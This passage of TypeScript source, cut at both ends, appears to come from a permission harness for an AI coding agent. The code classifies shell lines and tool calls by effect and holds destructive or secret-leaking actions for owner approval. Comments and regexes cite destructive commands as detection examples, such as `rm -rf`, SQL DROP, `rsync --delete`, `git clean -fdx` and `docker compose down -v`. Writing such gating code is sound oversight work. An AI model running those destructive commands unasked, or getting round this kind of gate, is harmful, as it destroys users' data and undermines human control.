        all.push(scope);
      }
      return scope;
    };
    const pathScope = (word: string, at: string | undefined, pattern?: string): DenialScope | undefined => {
      if (word === UNKNOWN) {
        // A glob or a word known only when it runs: what its fixed directory holds (resolve.ts), when that is known.
        if (pattern === undefined) return undefined;
        const found = this.couldBe(pattern, at);
        if (found.anywhere || !found.fixed.length) return undefined;
        const path = found.fixed[0];
        return scopeOf({ kind: "path", name: path, says: [displayPath(path, this.home)], glob: true });
      }
      if (/^[a-z][\w+.-]*:\/\//i.test(word) || word.startsWith("-")) return undefined;
      if (at === undefined && !isAbsolute(word) && !word.startsWith("~")) return undefined;
      const path = this.classify(word, at ?? cwd).path;
      return scopeOf({ kind: "path", name: path, says: [displayPath(path, this.home), word] });
    };
    let unit: { effects: EffectClass[]; scopes: DenialScope[]; destroys?: boolean; globs?: string[]; runtime?: RuntimeOperand[] } | undefined;
    const effect = (value: EffectClass) => {
      if (unit && !unit.effects.includes(value)) unit.effects.push(value);
    };
    const facts = this.riskFacts();
    for (const [index, item] of line.commands.entries()) {
      // A pipeline is one unit: what `| xargs rm` deletes is what the command before it named.
      if (!unit || line.commands[index - 1]?.joint !== "|") {
        unit = { effects: [], scopes: [] };
        units.push(unit);
      }
      const add = (scope: DenialScope | undefined) => {
        if (scope && unit && !unit.scopes.includes(scope)) unit.scopes.push(scope);
      };
      // What destroys (round 6, W3: the other-task floor): a delete, erase or stop by the program tables, a move away.
      if (this.destroys(item)) unit.destroys = true;
      // Operands known only when it runs (round 6 step 2, flow.ts): the possible set its producers could hand it.
      const runtime = this.runtimeOf(line.commands, index, cwd);
      if (runtime) {
        unit.destroys = true;
        for (const effect of runtime.operand.effects ?? []) if (!unit.effects.includes(effect)) unit.effects.push(effect);
        if (runtime.operand.root !== undefined) add(pathScope(runtime.operand.root, item.cwd));
        if (runtime.operand.kinds.some((kind) => kind !== "path")) (unit.runtime ??= []).push(runtime.operand);
        if (runtime.globs.length) (unit.globs ??= []).push(...runtime.globs);
      }
      // The globs it is given, canonical (resolve.ts): what they could match is what it acts on.
      for (const pattern of item.patterns ?? []) {
        if (pattern === undefined || !/[*?[]/.test(pattern)) continue;
        const resolved = resolvePattern(pattern, { home: this.home, cwd: this.paths.canonical(item.cwd ?? cwd, this.cwd) });
        if (!resolved.anywhere) (unit.globs ??= []).push(...resolved.globs);
      }
      for (const [at, path] of item.writes.entries()) {
        effect("change");
        add(pathScope(path, item.cwd, item.writePatterns?.[at]));
      }
      for (const [at, path] of item.reads.entries()) {
        effect("read");
        add(pathScope(path, item.cwd, item.readPatterns?.[at]));
      }
      // What only runs what follows it (a shell whose script was read) or moves the shell (`cd`) is no part of it;
      // an inert filter still reads what it names (`cat f`, `head f`).
      if (!item.words.length || item.script === true || DIRECTORY_BUILTINS.has(item.words[0] ?? "")) continue;
      const program = basename(item.words[0] ?? "");
      const tool = readTool(item.words);
      actions.add(tool && "row" in tool ? [program, ...tool.row.sub].join(" ") : program);
      // `GH_REPO=o/r gh …` is `gh … --repo o/r` (schema.ts `ENV_OPTIONS`): the same request in either spelling.
      // Destinations some programs write that their tables read as a transfer or a query (iteration 4): rsync's local
      // destination (`--delete` destroys what it lacks there), a database file a SQL client changes (`sqlite3 F 'DROP …'`).
      {
        const inner = unwrapped(item.words);
        const name = basename(inner[0] ?? "");
        const positionals = inner.slice(1).filter((word) => !word.startsWith("-") && word !== UNKNOWN);
        let destination: string | undefined;
        let destroying = false;
        if (name === "rsync" && positionals.length >= 2 && !/^[^/]*:/.test(positionals.at(-1)!)) {
          destination = positionals.at(-1);
          destroying = inner.some((word) => /^--(delete|delete-\w+|del|remove-source-files)$/.test(word));
        }
        if (/^(sqlite3|sqlite|duckdb)$/.test(name) && positionals.length >= 1) {
          const sql = positionals.slice(1).join(" ") + (item.input ?? "");
          if (/\b(drop|delete|update|insert|alter|create|replace|vacuum)\b/i.test(sql)) {
            destination = positionals[0];
            destroying = /\b(drop|delete)\b/i.test(sql);
          }
        }
        // A unit of its own: what it does to its sources is no part of it.
        const scope = destination !== undefined && (item.cwd !== undefined || isAbsolute(destination) || destination.startsWith("~")) ? pathScope(destination, item.cwd) : undefined;
        if (scope) units.push({ effects: ["change"], scopes: [scope], ...(destroying ? { destroys: true } : {}) });
      }
      // An image published by a build (iteration 4: `docker buildx build --push -t X`, `build --push`, `buildx bake --push`,
      // `compose push`): a push of that image, as `docker push X` is.
      {
        const inner = unwrapped(item.words);
        if (/^(docker|podman)$/.test(basename(inner[0] ?? "")) && ((inner.includes("build") || inner.includes("bake")) && inner.some((word) => word === "--push" || /^--output=.*type=registry/.test(word)) || (inner[1] === "compose" && inner.includes("push")))) {
          effect("push");
          for (const [at, word] of inner.entries()) {
            const tag = word === "-t" || word === "--tag" ? inner[at + 1] : /^--tag=(.+)$/.exec(word)?.[1];
            if (tag && tag !== UNKNOWN) add(scopeOf({ kind: "image", name: tag, says: [tag] }));
          }
        }
      }
      // Scaling a workload to nothing stops it (iteration 2: `kubectl scale … --replicas=0`), whatever the tool calls it.
      if (/^(kubectl|oc)$/.test(basename(unwrapped(item.words)[0] ?? "")) && unwrapped(item.words).includes("scale") && unwrapped(item.words).some((word, at, all) => word === "--replicas=0" || (word === "--replicas" && all[at + 1] === "0"))) {
        effect("stop");
        unit.destroys = true;
      }
      // A publish of the folder's own package (schema.ts `FOLDER_PUBLISHERS`): that package, by whichever tool.
      const published = folderPackage(unwrapped(item.words), item.cwd === undefined ? undefined : this.paths.canonical(item.cwd, this.cwd), readText);
      if (published !== undefined) {
        effect("publish");
        add(scopeOf({ kind: "package", name: published, says: [published.replace(/^folder:.*\//, "")] }));
      }
      const found = commandEffects(withEnvOptions(item.words, envPrefixOf(item)), {
        sink: (words) => sinkOf(viewOf(words)),
        current: program === "git" ? this.gitAt(item.cwd ?? cwd)?.current : undefined,
      });
      for (const value of found.effects) effect(value);
      for (const target of found.targets) {
        if (target.kind === "path" || target.kind === "worktree") add(pathScope(target.name, item.cwd));
        else add(scopeOf({ kind: target.kind, name: target.name, ...(target.remote ? { remote: target.remote } : {}), ...(target.repo ? { repo: target.repo } : {}), ...(target.scope ? { scope: target.scope } : {}), ...(target.type ? { type: target.type } : {}), says: [target.name] }));
      }
      const offset = item.words.length - (item.patterns?.length ?? item.words.length);
      // A search that picks what it acts on (`find . -name '*.pyc' -delete`): its roots are where it looks, not what it
      // destroys (round 6 step 2); what its tests pick is its possible set (`runtimeOf`).
      const picks = /^(find|gfind|fd)$/.test(program) && item.words.some((word) => FIND_TESTS.test(word));
      for (const word of found.paths) {
        const at = item.words.indexOf(word);
        const scope = pathScope(word, item.cwd, word === UNKNOWN ? undefined : item.patterns?.[at - offset]);
        add(scope && picks ? { ...scope, glob: true } : scope);
      }
      // Globs and words known only when it runs, by their fixed directory.
      for (const [at, pattern] of (item.patterns ?? []).entries()) if (pattern !== undefined && item.words[at + offset] === UNKNOWN && at + offset > 0) add(pathScope(UNKNOWN, item.cwd, pattern));
      // Inline code (round 6 step 2, code.ts `scanCode`): the files its literals name and the hosts its URLs reach are
      // what it acts on, with what the code does to them (`CODE_DELETES`: a delete destroys), for denials and the floor.
      const inline = codeOf(runWords(item.words), UNKNOWN, undefined);
      if (inline && inline.source.from === "inline" && inline.interpreter.language !== "shell") {
        const scan = scanCode(inline.source.text, inline.interpreter.language as Parameters<typeof scanCode>[1], secretName);
        const deletes = CODE_DELETES.test(inline.source.text);
        // A delete call's literal argument is a path even when bare (`shutil.rmtree('data')`; iteration 3).
        const bare = deletes ? [...inline.source.text.matchAll(/\b(?:rmtree|rmSync|rmdirSync|unlinkSync|unlink|rmdir|remove|removedirs|rm_rf|rm_r|rm|delete)\s*\(\s*['"]([\w.@+-]+)['"]/g)].map((match) => match[1]) : [];
        for (const path of [...scan.paths, ...bare.map((name) => `./${name}`)]) {
          if (!/[/~.]/.test(path) || /^[a-z][\w+.-]*:\/\//i.test(path)) continue;
          const scope = pathScope(resolveText(path, this.home), item.cwd);
          if (!scope) continue;
          add(scope);
          effect(scan.writes || deletes ? "change" : "read");
          if (deletes) unit.destroys = true;
        }
        for (const url of scan.urls) {
          const host = /^[a-z][\w+.-]*:\/\/(?:[^@/]*@)?([^/:?#]+)/i.exec(url)?.[1];
          if (!host) continue;
          add(scopeOf({ kind: "host", name: host, says: [host] }));
          effect("send");
        }
      }
      // What the catalogue says it destroys or stops (a simulator, a container, a worktree).
      const destroyed = targetsOf(item, this.catalogueFacts());
      for (const group of destroyed?.targets ?? []) {
        const entity = group[0];
        if (!entity) continue;
        if (entity.kind === "path" || entity.kind === "worktree") add(pathScope(entity.name, undefined));
        else add(scopeOf({ kind: entity.kind, name: entity.name, says: [entity.name], ...(entity.remote ? { remote: entity.remote } : {}) }));
        effect(destroyed!.op === "stop" ? "stop" : "change");
      }
    }
    const assessments = [line, ...(line.assessments ?? [])];
    for (const assessment of assessments) if (assessment.data && unit) unit.scopes.push(...[pathScope(assessment.data, cwd)].filter((scope): scope is DenialScope => scope !== undefined));
    // The targets the line was read for (a danger's), typed.
    for (const target of read ? ("targets" in read ? read.targets : (read.known ?? [])) : []) {
      const scope = target.kind === "path" || target.kind === "worktree" ? pathScope(target.value, target.dir) : scopeOf({ kind: target.kind, name: target.value, says: [target.value], ...(target.remote ? { remote: target.remote } : {}) });
      if (scope && units.length && !units.some((item) => item.scopes.includes(scope))) units.at(-1)!.scopes.push(scope);
    }
    const concern = assessments.find((assessment) => assessment.concern)?.concern ?? (line.tier === "danger" ? line.key : undefined);
    const named = units.filter((item) => item.scopes.length || item.globs?.length || item.runtime?.length);
    const effects = [...new Set(units.flatMap((item) => item.effects))];
    const lineScope = (): DenialScope => scopeOf({ kind: "line", name: command });
    return {
      tool: "bash",
      actions: [...actions],
      ...(concern ? { concern } : {}),
      // With the options an environment prefix stands for (`GH_REPO=o/r` is `--repo o/r`; schema.ts `ENV_OPTIONS`).
      tokens: line.commands.flatMap((item) => withEnvOptions(item.words, envPrefixOf(item)).slice(1).flatMap((word) => (word === UNKNOWN ? [] : /^--[^=]+=./.test(word) ? [word.slice(word.indexOf("=") + 1)] : word.startsWith("-") ? [] : [word]))),
      argv: line.commands.flatMap((item) => withEnvOptions(item.words, envPrefixOf(item)).slice(1).flatMap((word) => (word === UNKNOWN ? [] : /^--[^=]+=./.test(word) ? [word.slice(0, word.indexOf("=")), word.slice(word.indexOf("=") + 1)] : [word]))),
      scopes: all.length ? all : [lineScope()],
      units: named.length
        ? // A unit known only by its possible set (no named scope) is also its line, so the same line asked again meets it (final pass).
          named.map((item) => ({ effects: item.effects.length ? item.effects : ["run"], scopes: item.scopes.length ? item.scopes : [lineScope()], ...(item.destroys ? { destroys: true } : {}), ...(item.globs?.length ? { globs: item.globs } : {}), ...(item.runtime?.length ? { runtime: item.runtime } : {}) }))
        : [{ effects: effects.length ? effects : ["run"], scopes: [lineScope()], ...(units.some((item) => item.destroys) ? { destroys: true } : {}), ...(units.some((item) => item.globs?.length) ? { globs: units.flatMap((item) => item.globs ?? []) } : {}), ...(units.some((item) => item.runtime?.length) ? { runtime: units.flatMap((item) => item.runtime ?? []) } : {}) }],
    };
  }

  /**
   * The one check every entry point makes before it allows (round 6, W1; `ENTRY_POINTS`): the owner's denials
   * (denials.ts) and the floor's `before` rows (floor.ts) — the permission system, another task's work this
   * destroys (`otherTaskOf`), and whatever the caller adds (`subject`). Undefined: nothing holds it, and it
   * passes as before. Cheap when nothing can match: no denial in this chat, nothing destroyed, no other chat.
   */
  async gate(entry: EntryPoint, cls: ActionClass, subject: FloorSubject = {}): Promise<FloorHit | undefined> {
    const denied = this.denials.any() ? await this.deniedLike(cls) : undefined;
    const other = subject.otherTask !== undefined ? { floor: subject.otherTask } : await this.otherTaskOf(cls);
    const hit = floorOf(
      {
        ...subject,
        ...(denied?.active ? { ownerDenied: `you denied \`${denied.active.denial.what}\` (${denied.active.denial.at.slice(0, 16).replace("T", " ")} UTC) and haven't asked for it since` } : {}),
        ...(other?.floor ? { otherTask: other.floor } : {}),
      },
      "before",
    );
    // Asked for since in words that also defer (denials.ts `deferredLift`): reviewed by the judge, not the floor.
    // Another chat's file or folder inside this chat's working tree, lineage unknown (`otherTaskOf`): the same.
    const reviewed: FloorHit | undefined = hit
      ? undefined
      : denied?.review
        ? { id: "owner-denied", reason: "you denied a request like it in this chat", detail: `you denied \`${denied.review.denial.what}\`; since then you wrote "${denied.review.word.slice(0, 120)}"`, review: true }
        : other?.review
          ? { id: "other-task", reason: "it destroys what another chat made in this working tree", detail: other.review, review: true }
          : undefined;
    this.gated?.push({ entry, ...(hit ? { held: hit.id } : reviewed ? { held: `${reviewed.id}-review` } : {}) });
    return hit ?? reviewed;
  }

  /** A file tool's (or a tool's) request as an action class: its effect and its paths (denials.ts), as `elevate` reads one. */
  fileClass(tool: string, capability: Capability, paths: readonly string[], op?: AccessRequest["op"]): ActionClass {
    const scopes: DenialScope[] = paths.map((path) => ({ kind: "path" as const, name: path, says: [displayPath(path, this.home)] }));
    // A delete or a move away destroys the file (a patch's operation; `AccessRequest.op`), as `rm`/`mv` of it do.
    const destroys = capability === "write" && op !== undefined;
    return { tool, actions: destroys ? [capability, op] : [capability], scopes, units: [{ effects: [capability === "write" ? "change" : "read"], scopes, ...(destroys ? { destroys: true } : {}) }], tokens: paths };
  }

  /** A tool's (MCP, extension) request as an action class: its own effect, its input as the line, and the input's words for the safety net. */
  private toolClass(name: string, input: unknown): ActionClass {
    let rendered = "";
    try {
      rendered = JSON.stringify(input) ?? "";
    } catch {
      rendered = String(input);
    }
    const scopes: DenialScope[] = [{ kind: "line", name: `${name} ${rendered.slice(0, 2000)}` }];
    const words = [...rendered.matchAll(/"((?:[^"\\]|\\.)*)"/g)].map((match) => match[1]).filter((word) => word.length >= 2 && word.length <= 400);
    // The files it names, as a unit of their own (round 6 step 2): denials, the permission system and other tasks' work meet them.
    const files = this.toolPaths(name, input);
    const fileScopes: DenialScope[] = files.paths.map((path) => ({ kind: "path" as const, name: path, says: [displayPath(path, this.home)] }));
    const fileUnit = fileScopes.length ? [{ effects: files.effects, scopes: fileScopes, ...(files.destroys ? { destroys: true } : {}) }] : [];
    return { tool: name, actions: [`tool:${name}`], scopes: [...scopes, ...fileScopes], units: [{ effects: [`tool:${name}` as EffectClass], scopes }, ...fileUnit], tokens: [...words, ...files.paths] };
  }

  /**
   * A command's operands known only when it runs (round 6 step 2, flow.ts `runtimeOperand`): the kinds and
   * name tests of what its producers could hand it, and for files, the globs a listing producer could print
   * (risk.ts `listingSet`: `find ROOT -name P -exec rm {} +`, `ls GLOB | xargs rm`) or the root a cleaner
   * empties (`ROOT_CLEANERS`). A file set no listing states stays unknown: it meets no other chat's files.
   */
  private runtimeOf(commands: readonly LineCommand[], index: number, cwd: string): { operand: RuntimeOperand; globs: string[] } | undefined {
    const item = commands[index];
    const raw = item.words;
    const first = basename(raw[0] ?? "");
    const inner = /^(xargs|parallel|find|gfind)$/.test(first) ? raw : unwrapped(raw);
    const at = this.paths.canonical(item.cwd ?? cwd, this.cwd);
    const cleaner = ROOT_CLEANERS.find((row) => row.program === basename(inner[0] ?? "") && row.sub.every((word, i) => inner[i + 1] === word));
    if (cleaner && !inner.some((word) => /^(-[a-zA-Z]*n[a-zA-Z]*|--dry-run)$/.test(word))) {
      // Its pathspecs, when it names any (`git clean -fdx src/`); else the folder it runs in.
      const operands = inner.slice(1 + cleaner.sub.length).filter((word, i, all) => word !== UNKNOWN && word !== "--" && !word.startsWith("-") && !/^(-e|--exclude)$/.test(all[i - 1] ?? ""));
      const roots = operands.length ? operands.map((word) => this.classify(word, at).path ?? word) : [at];
      return { operand: { kinds: ["path"], tests: [], by: inner.slice(0, 2).join(" ") }, globs: roots.map((root) => `${root.replace(/\/+$/, "")}/**`) };
    }
    // A project's resources destroyed as a group (flow.ts `GROUP_DESTROYERS`: `docker compose down -v`).
    const group = groupOperand(inner, item.cwd === undefined ? undefined : at);
    if (group) return { operand: group, globs: [] };
    const operand = runtimeOperand(commands, index, inner);
    if (!operand) return undefined;
    const globs: string[] = [];
    if (operand.kinds.includes("path") || operand.kinds.includes("worktree")) {
      // The producer: `find` itself for `-exec`, else the pipeline or substitution right before it.
      let start = index;
      while (start > 0 && (commands[start - 1].joint === "|" || commands[start - 1].joint === undefined)) start--;
      const pipe = /^(find|gfind)$/.test(first) ? [item] : commands.slice(start, index);
      const set = pipe.length ? listingSet(pipe) : undefined;
      for (const entry of set ?? []) {
        const pattern = entry.subtree && !/[*?[]/.test(entry.pattern) ? `${entry.pattern.replace(/\/+$/, "")}/**` : entry.pattern;
        const resolved = resolvePattern(pattern, { home: this.home, cwd: this.paths.canonical(entry.cwd ?? at, this.cwd) });
        if (!resolved.anywhere) globs.push(...resolved.globs);
      }
    }
    return { operand, globs };
  }

  /** Whether a command destroys what it names (round 6, W3): a delete, erase or stop by the program tables or the catalogue, a move away. */
  private destroys(item: LineCommand): boolean {
    const inner = unwrapped(item.words);
    const removal = remoteEffect(inner);
    if (removal && /^(delete|erase|destroy|stop)$/.test(removal.action)) return true;
    const row = readTool(inner);
    if (row && "row" in row && /^(delete|erase|destroy|stop)$/.test(row.row.action)) return true;
    if (basename(inner[0] ?? "") === "mv" || inner.includes("-delete")) return true;
    // A REST call that deletes or closes what its route names (schema.ts `apiDestroys`, round 6 step 2).
    if (apiDestroys(inner)) return true;
    // A schema-typed tool's subcommand whose verb deletes or kills (`tmux kill-session -t X`; iteration 2).
    const typed = typedTargets(inner);
    if (typed?.targets.length && DELETING_SUBCOMMAND.test(inner.slice(1).find((word) => !word.startsWith("-")) ?? "")) return true;
    const operation = targetsOf(item, this.catalogueFacts())?.op;
    return operation === "destroy" || operation === "stop";
  }

  /** A bash line as an action class (`lineClass`), for `gate`. */
  lineClassOf(command: string, cwd: string): ActionClass {
    const line = this.assess(command, cwd);
    return this.lineClass(line, command, cwd, undefined);
  }

  /**
   * `gate` for a bash line that would run without review (round 6, W1): one a saved rule allows outside the
   * sandbox or that only inspects (`bash:outside`: the whole floor, the line's own findings too), or one that
   * runs in the sandbox (`bash:sandbox`: denials and other tasks' work; the sandbox itself keeps secrets and
   * the permission system out of its reach). Reads the line only when a denial or another chat's ledger exists.
   */
  async gateLine(entry: "bash:outside" | "bash:sandbox" | "bash:escalate", command: string, cwd: string, assessed?: LineAssessment): Promise<FloorHit | undefined> {
    const line = entry === "bash:outside" ? (assessed ?? this.assess(command, cwd)) : undefined;
    const own = line ? this.alwaysAsk(line) : undefined;
    // Cheap first: with no denial, only a line that destroys something can meet another chat's work.
    const read = line ?? (this.denials.any() || this.othersMade().length ? (assessed ?? this.assess(command, cwd)) : undefined);
    if (!own && !this.denials.any() && (!read || !this.othersMade().length || !read.commands.some((item, index) => this.destroys(item) || this.runtimeOf(read.commands, index, cwd) !== undefined || this.runsScript(item) || gitDiscards(unwrapped(item.words)) !== undefined))) {
      this.gated?.push({ entry });
      return undefined;
    }
    const cls = this.lineClass(read ?? assessed ?? this.assess(command, cwd), command, cwd, undefined);
    const hit = await this.gate(entry, cls);
    return own ?? hit;
  }

  /** `gate` for a tool call (MCP, extension) its setting or an earlier approval allows. */
  async gateTool(entry: "tool:setting" | "tool:approval", name: string, input: unknown): Promise<FloorHit | undefined> {
    // Round 6 step 2: the floor too, not only denials — the files its input names (`toolPaths`), by what its name says it does.
    const cls = this.toolClass(name, input);
    const typed = cls.units.slice(1);
    const changes = typed.filter((unit) => unit.effects.includes("change"));
    const system = changes.flatMap((unit) => unit.scopes).find((scope) => this.riskFacts().permissionSystem?.(scope.name));
    if (!this.denials.any() && !system && !((typed.some((unit) => unit.destroys) || changes.length) && this.othersMade().length)) {
      this.gated?.push({ entry });
      return undefined;
    }
    return this.gate(entry, cls, system ? { permissionSystemPath: displayPath(system.name, this.home) } : {});
  }

  /**
   * Full access (`floorOnly`): a bash line runs as written, outside the sandbox and without review, unless
   * the floor holds it (floor.ts: a secret leaving this machine, a change to the permission system — this
   * chat's level file among it —, the owner's own rule or Deny, another task's work). Then only the owner
   * may run it, once. What the floor would send for review runs: there is no review at Full access.
   */
  async fullAccessCommand(command: string, cwd: string, ctx: RequestContext): Promise<FullAccessOutcome> {
    this.refresh();
    const held = await this.gateLine("bash:outside", command, cwd);
    if (!held || held.review) return { ok: true };
    return this.askAtFullAccess({ kind: "escalate", tool: "bash", command, cwd, lines: [fact("Command", command)], cls: () => this.lineClassOf(command, cwd), what: command }, held, ctx);
  }

  /** Full access (`floorOnly`): a file tool's writes the floor holds (the permission system, the owner's Deny, another task's work). */
  async fullAccessFiles(requests: readonly AccessRequest[], call: CallInfo, ctx: RequestContext): Promise<FullAccessOutcome> {
    this.refresh();
    for (const request of requests) {
      if (request.capability !== "write") continue;
      const canonical = this.classify(request.path, ctx.cwd).path;
      const cls = this.fileClass(call.tool, request.capability, [canonical], request.op);
      const held = await this.gate("file:policy", cls, { permissionSystemPath: this.systemFloorPath(request.capability, canonical) });
      if (!held || held.review) continue;
      const shown = displayPath(canonical, this.home);
      const outcome = await this.askAtFullAccess({ kind: "access", tool: call.tool, paths: [canonical], ...(request.diff ? { diff: request.diff } : {}), lines: [fact("Path", shown), ...(request.diff ? [fact("Change", request.diff.slice(0, 2000))] : [])], cls: () => cls, what: `${call.tool} ${shown}` }, held, ctx);
      if (!outcome.ok) return outcome;
    }
    return { ok: true };
  }

  /** Full access (`floorOnly`): an MCP or extension tool's call the floor holds (the files its input names). */
  async fullAccessTool(name: string, input: unknown, ctx: RequestContext): Promise<FullAccessOutcome> {
    this.refresh();
    const held = await this.gateTool("tool:setting", name, input);
    if (!held || held.review) return { ok: true };
    return this.askAtFullAccess({ kind: "tool", tool: name, input, lines: [fact("Tool", name)], cls: () => this.toolClass(name, input), what: name }, held, ctx);
  }

  /** The owner decides a request the floor holds at Full access: once, or not at all. */
  private async askAtFullAccess(
    request: { kind: "escalate" | "access" | "tool"; tool: string; command?: string; cwd?: string; paths?: string[]; diff?: string; input?: unknown; lines: string[]; cls: () => ActionClass; what: string },
    held: FloorHit,
    ctx: RequestContext,
  ): Promise<FullAccessOutcome> {
    const started = Date.now();
    const audit: AuditRecord = { tool: request.tool, ...(request.command ? { command: request.command } : {}), ...(request.paths ? { paths: request.paths } : {}), capability: request.kind === "escalate" ? "escalate" : "write", decision: "deny", decidedBy: "policy", kind: `full access, held by the floor: ${held.reason}` };
    const finish = (record: Partial<AuditRecord>) => this.audit.write({ ...audit, latencyMs: Date.now() - started, ...record } as AuditRecord);
    if (!ctx.hasUI) {
      const reason = `Permission denied: ${held.reason} (${held.detail}). Even at Full access only the user can allow this, and no one is here to approve it.`;
      finish({ reason, prompted: false });
      return { ok: false, reason };
    }
    return this.serialized(async () => {
      const lines = [fact("Note", `This always asks, at Full access too: ${homeRelative(held.detail, this.home)}.`), ...request.lines];
      const question = request.kind === "escalate" ? "Run this command?" : request.kind === "access" ? "Allow this change?" : `Allow the ${request.tool} tool?`;
      const allow = request.kind === "escalate" ? RUN_ONCE : HUMAN.once;
      const card = await this.fullAccessCard(request, held, [allow, HUMAN.deny, HUMAN.stop], ctx);
      const title = `${question}\n\nContext:\n${lines.join("\n")}${promptLine(request.kind, ctx.toolCallId, card)}`;
      const shown = Date.now();
      const choice = await ctx.ui.select(title, [allow, HUMAN.deny, HUMAN.stop], { signal: ctx.signal, timeout: this.config.ask.timeoutMs ?? undefined });
      const nobody = unanswered(choice, shown, this.config.ask.timeoutMs, ctx.signal);
      const asked = { prompted: true, choice: nobody ?? choice, decidedBy: "user" as const };
      switch (choice) {
        case allow:
          finish({ decision: "allow", scope: "once", ...asked });
          return { ok: true };
        case HUMAN.stop:
          this.denials.record(forRecord(request.cls()), request.what, this.ownerWords);
          finish({ decision: "abort", ...asked });
          ctx.abort?.();
          return { ok: false, reason: "The user denied this and stopped the turn.", abort: true };
        case HUMAN.deny: {
          this.denials.record(forRecord(request.cls()), request.what, this.ownerWords);
          const reason = `The user denied this (${held.reason}).`;
          finish({ ...asked, reason });
          return { ok: false, reason: `${reason} Continue without it or ask the user.` };
        }
        default:
          finish({ ...asked, decision: "dismissed", reason: `No answer (${nobody ?? "not one of the options"}).` });
          return { ok: false, reason: UNANSWERED };
      }
    });
  }

  /**
   * The files a tool's input names (round 6 step 2, data): string values under keys that name a file (`TOOL_PATH_KEYS`)
   * or shaped like one (absolute, `~/`, `file://`), canonical; and what the tool's name says it does to them
   * (`TOOL_VERBS`): a write changes, a delete or move destroys, anything else reads. Undefined effect words: read.
   */
  private toolPaths(name: string, input: unknown): { effects: EffectClass[]; destroys: boolean; paths: string[] } {
    const paths: string[] = [];
    const visit = (value: unknown, key: string, depth: number) => {
      if (depth > 4 || paths.length >= 32) return;
      if (typeof value === "string") {
        const uri = /^file:\/\//i.test(value) ? decodeURIComponent(value.replace(/^file:\/\/(localhost)?/i, "")) : undefined;
        const shaped = uri ?? (value.startsWith("/") || value.startsWith("~/") ? value : TOOL_PATH_KEYS.test(key) && value.length < 1024 && !/\s{2}|\n/.test(value) && !/^[a-z][\w+.-]*:\/\//i.test(value) ? value : undefined);
        if (shaped) paths.push(this.classify(shaped, this.cwd).path);
      } else if (Array.isArray(value)) for (const item of value) visit(item, key, depth + 1);
      else if (value && typeof value === "object") for (const [k, v] of Object.entries(value)) visit(v, k, depth + 1);
    };
    visit(input, "", 0);
    const words = name.toLowerCase().split(/[^a-z]+|(?<=[a-z])(?=[A-Z])/);
    const destroys = words.some((word) => TOOL_VERBS.destroy.includes(word));
    const changes = destroys || words.some((word) => TOOL_VERBS.change.includes(word));
    return { effects: [changes ? "change" : "read"], destroys, paths: [...new Set(paths)] };
  }

  /**
   * The floor's `other-task` detail for what a request destroys (round 6, W3): an entity of any kind that
   * another chat's ledger says it made or started — the same entity, one inside it, or one a glob of the
   * request could match — and that this chat's own ledger doesn't hold, its task (`taskId`) isn't the other
   * chat's, and the owner's words don't name. Only destroying effects (`DenialUnit.destroys`: delete, erase,
   * move away, stop); a change of a file's contents is no destruction.
   *
   * `review` instead of `floor` (round 6 narrowing): when the lineage is unknown (this chat or the other chat's
   * entry has no task id), a kind round 6 first brought under the floor that has a place in the file system
   * (ledger.ts `OTHER_TASK_FLOOR`: `since: 6`, `located`), destroyed inside this chat's own working tree
   * (`inWorkingTree`), is the judge's to decide, with "another chat made it" as evidence. Elsewhere (/tmp, another
   * worktree), with both task ids known and different, and for every kind the floor held before, it floors.
   */
  private async otherTaskOf(cls: ActionClass): Promise<{ floor?: string; review?: string } | undefined> {
    const units = cls.units.filter((unit) => unit.destroys);
    // Content writes (final pass): a change of a file inside a working tree another task made, outside this chat's own.
    const writes = cls.units
      .filter((unit) => !unit.destroys && unit.effects.includes("change"))
      .flatMap((unit) => unit.scopes.filter((scope) => scope.kind === "path" && !scope.glob).map((scope) => scope.name))
      .filter((path) => !this.inOwnTrees(path));
    if (!units.length && !writes.length) return undefined;
    const others = this.othersMade()
      .map((entry) => {
        const kind = ledgerKind(entry.kind) ?? entry.kind;
        return { ...entry, kind, name: kind === "path" || kind === "worktree" ? this.paths.canonical(entry.name, this.cwd) : entry.name };
      })
      .filter((entry) => taskRelation(this.taskId, entry.task) !== "same");
    if (!others.length) return undefined;
    // Held for review, not the floor: lineage unknown, a kind new to the floor in round 6 with a place, and what is
    // destroyed (the entity, or the folder holding it that the request names) inside this chat's working tree.
    const reviewed = (entry: LedgerEntry, destroyed: string): boolean => {
      const row = OTHER_TASK_FLOOR[entry.kind];
      return row?.since === 6 && row.located && taskRelation(this.taskId, entry.task) === "unknown" && this.inWorkingTree(entry.name) && this.inWorkingTree(destroyed);
    };
    const found = (): { what: string; why: string; review: boolean }[] => {
      const out: { what: string; why: string; review: boolean }[] = [];
      const seen = new Map<string, { review: boolean }>();
      const note = (entry: LedgerEntry, how: string, destroyed: string, blind = false) => {
        const what = `${entry.kind} ${entry.name}`;
        const review = blind || reviewed(entry, destroyed);
        const before = seen.get(what);
        // The same entity reached two ways: the floor's way wins.
        if (before) {
          if (before.review && !review) before.review = false;
          return;
        }
        if (this.ownerNames([entry.name, basename(entry.name)]) !== undefined) return;
        const item = { what, why: `another chat (${entry.chatId ?? "unknown"}) ${entry.action === "start" ? "started" : "made"} it${how}`, review };
        seen.set(what, item);
        out.push(item);
      };
      // Another task's working tree is its work in progress: a write into it is no less its resource than a delete.
      for (const path of writes) {
        if (this.created.ledger.covers({ kind: "path", name: path })) continue;
        for (const entry of others) {
          if (entry.kind !== "worktree" && !(entry.kind === "path" && isCheckout(entry.name))) continue;
          if (path === entry.name || isUnder(path, entry.name)) note(entry, `; this writes ${displayPath(path, this.home)} in that working tree`, path);
        }
      }
      for (const unit of units) {
        for (const scope of unit.scopes) {
          // A glob's fixed folder is where it looks, not what it destroys: its globs say that (below).
          if (scope.kind === "line" || scope.glob) continue;
          const kind = ledgerKind(scope.kind);
          if (!kind) continue;
          const target: LedgerEntity = { kind, name: scope.name };
          if (this.created.ledger.covers(target)) continue;
          for (const entry of others) {
            const made = { ...entry, repo: undefined, remote: undefined };
            if (entryCovers(made, target)) note(entry, "", target.name);
            else if ((kind === "path" || kind === "worktree") && (made.kind === "path" || made.kind === "worktree") && isUnder(made.name, target.name)) note(entry, `, inside ${scope.name}`, target.name);
            // What it destroys inside another task's working tree (iteration 4: `rsync --delete SRC OTHER/src/`, `rm -rf
            // OTHER/src`), as a write into it is (b6-178): outside this chat's own trees.
            else if ((kind === "path" || kind === "worktree") && (made.kind === "worktree" || (made.kind === "path" && isCheckout(made.name))) && isUnder(target.name, made.name) && !this.inOwnTrees(target.name)) note(entry, `; this destroys ${displayPath(target.name, this.home)} in that working tree`, target.name);
          }
        }
        // Operands known only when it runs (flow.ts): another chat's entity of a kind they take, passing every producer test.
